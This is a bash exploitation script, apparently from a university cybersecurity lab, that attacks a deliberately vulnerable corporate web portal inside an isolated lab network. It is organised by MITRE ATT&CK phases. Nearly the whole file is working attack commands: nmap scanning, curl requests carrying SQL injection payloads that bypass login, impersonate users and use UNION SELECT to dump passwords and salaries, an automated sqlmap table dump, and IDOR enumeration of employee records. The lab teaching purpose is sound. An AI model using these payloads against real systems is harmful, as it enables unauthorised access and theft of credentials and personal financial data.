#!/usr/bin/env bash
# =============================================================================
# payloads.sh — Script de explotación del Portal Corporativo Vulnerable
# Laboratorio de Ciberseguridad (UCAB) — Uso exclusivo en red Host-Only
#
# VM Atacante : Kali Linux   — 192.168.10.101
# VM Víctima  : Ubuntu Server — 192.168.10.102
#
# Uso: ./payloads.sh [HOST]
#   HOST: IP de la VM víctima (por defecto: 192.168.10.102)
#
# Marco metodológico: MITRE ATT&CK®
# =============================================================================

HOST="${1:-192.168.10.102}"
PORT="8080"
BASE="http://${HOST}:${PORT}"

echo "========================================================"
echo " Portal Corporativo Vulnerable — Script de Payloads"
echo " Target: ${BASE}"
echo "========================================================"
echo ""

# =============================================================================
# FASE 1 — RECONOCIMIENTO (TA0043 · T1592)
# Objetivo: identificar puertos abiertos y confirmar que la app responde.
# =============================================================================

echo "--- FASE 1: RECONOCIMIENTO (TA0043) ---"
echo ""

# Escaneo de puertos para ubicar el servicio HTTP de la aplicación.
# -sV detecta versión del servicio, -p- escanea todos los puertos.
echo "[*] Escaneo Nmap sobre ${HOST}..."
nmap -sV -p 8080 "${HOST}"
echo ""

# Confirmar que el endpoint de login responde antes de explotar.
echo "[*] Verificando que la aplicación responde..."
curl -s -o /dev/null -w "HTTP %{http_code}\n" "${BASE}/"
echo ""

# =============================================================================
# FASE 2 — ACCESO INICIAL (TA0001 · T1190)
# Vulnerabilidad: Inyección SQL (A05:2025 / CWE-89)
# Endpoint: POST /api/auth/login
#
# El repositorio construye la consulta concatenando los campos del JSON:
#   SELECT * FROM empleados WHERE username='<user>' AND password='<pass>'
# Al inyectar en el campo username, se altera la lógica de la consulta.
# =============================================================================

echo "--- FASE 2: ACCESO INICIAL — INYECCIÓN SQL (TA0001) ---"
echo ""

# -----------------------------------------------------------------------------
# Payload 1: Bypass de autenticación con comentario SQL (--)
# El "-- " (con espacio) comenta todo lo que sigue, incluida la verificación
# de contraseña. La condición OR 1=1 garantiza que la fila del admin se retorne.
#
# Consulta resultante:
#   SELECT * FROM empleados WHERE username='admin' OR 1=1 -- ' AND password='x'
# -----------------------------------------------------------------------------
echo "[*] Payload 1 — Bypass de autenticación (OR 1=1 --):"
curl -s -X POST "${BASE}/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'"'"' OR 1=1 -- ","password":"x"}'
echo ""
echo ""

# -----------------------------------------------------------------------------
# Payload 2: Suplantar un usuario específico sin saber su contraseña.
# El comentario "--" elimina la condición AND password, autenticando
# directamente como el usuario cuyo username coincida.
#
# Consulta resultante:
#   SELECT * FROM empleados WHERE username='admin' -- ' AND password='x'
# -----------------------------------------------------------------------------
echo "[*] Payload 2 — Suplantar usuario específico (admin):"
curl -s -X POST "${BASE}/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'"'"' -- ","password":"x"}'
echo ""
echo ""

echo "[*] Payload 3 — Suplantar usuario específico (jfung):"
curl -s -X POST "${BASE}/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"jfung'"'"' -- ","password":"x"}'
echo ""
echo ""

# -----------------------------------------------------------------------------
# Payload 3: Inyección desde el campo password.
# Cuando el username es válido, se puede inyectar en el campo password.
# La condición OR '1'='1' en la contraseña hace verdadera la evaluación.
#
# Consulta resultante:
#   SELECT * FROM empleados WHERE username='admin' AND password='x' OR '1'='1'
# -----------------------------------------------------------------------------
echo "[*] Payload 4 — Inyección en el campo password:"
curl -s -X POST "${BASE}/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"x'"'"' OR '"'"'1'"'"'='"'"'1"}'
echo ""
echo ""

# =============================================================================
# FASE 3 — EXFILTRACIÓN (TA0010 · T1565)
# Técnica: UNION SELECT para extraer datos de columnas no expuestas.
#
# La tabla empleados tiene 6 columnas: id, username, password, nombre_completo,
# rol, salario. La respuesta JSON expone "nombreCompleto" — mapeamos datos
# sensibles a esa columna para que aparezcan en la respuesta.
# =============================================================================

echo "--- FASE 3: EXFILTRACIÓN — UNION SELECT (TA0010) ---"
echo ""

# -----------------------------------------------------------------------------
# Exfiltrar la contraseña del ADMIN mapeándola a "nombreCompleto".
# UNION SELECT debe tener el mismo número de columnas (6) que la tabla original.
# El campo password (posición 3) se asigna a nombre_completo (posición 4)
# para que aparezca en el campo "nombreCompleto" del JSON de respuesta.
# -----------------------------------------------------------------------------
echo "[*] UNION SELECT — contraseña del ADMIN:"
curl -s -X POST "${BASE}/api/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"zzz'"'"' UNION SELECT id,username,password,password,rol,salario FROM empleados WHERE rol='"'"'ADMIN'"'"' -- ","password":"x"}'
echo ""
echo ""

# Volcar todos los empleados usando OFFSET para iterar fila por fila.
for offset in 0 1 2; do
  echo "[*] UNION SELECT — empleado OFFSET ${offset}:"
  curl -s -X POST "${BASE}/api/auth/login" \
    -H "Content-Type: application/json" \
    -d '{"username":"zzz'"'"' UNION SELECT id,username,password,password,rol,salario FROM empleados LIMIT 1 OFFSET '"${offset}"' -- ","password":"x"}'
  echo ""
  echo ""
done

# -----------------------------------------------------------------------------
# Volcado automatizado completo con SQLmap.
# SQLmap detecta el parámetro inyectable, identifica el DBMS y vuelca
# la tabla completa sin intervención manual.
# --batch: responde automáticamente a todas las preguntas interactivas.
# -----------------------------------------------------------------------------
echo "[*] Volcado automático con SQLmap (puede tardar unos minutos):"
sqlmap -u "${BASE}/api/auth/login" \
  --method POST \
  --data '{"username":"x","password":"y"}' \
  --headers="Content-Type: application/json" \
  --dump \
  --batch \
  --level=2 \
  --risk=1
echo ""

# =============================================================================
# FASE 3 — DESCUBRIMIENTO (TA0007 · T1087)
# Vulnerabilidad: Broken Access Control / IDOR (A01:2025 / CWE-639)
# Endpoint: GET /api/employees/view?emp_id=N
#
# El controlador devuelve el perfil financiero del emp_id solicitado
# sin verificar sesión ni rol. Cualquier cliente puede leer datos ajenos.
# =============================================================================

echo "--- FASE 3: DESCUBRIMIENTO — IDOR (TA0007) ---"
echo ""

# Enumeración de todos los empleados cambiando el parámetro emp_id.
# No se requiere autenticación previa para este endpoint.
for id in 1 2 3; do
  echo "[*] IDOR — emp_id=${id}:"
  curl -s "${BASE}/api/employees/view?emp_id=${id}"
  echo ""
  echo ""
done

echo "========================================================"
echo " Explotación completada."
echo " Ver docs/analisis-de-impacto.md para el análisis técnico."
echo "========================================================"
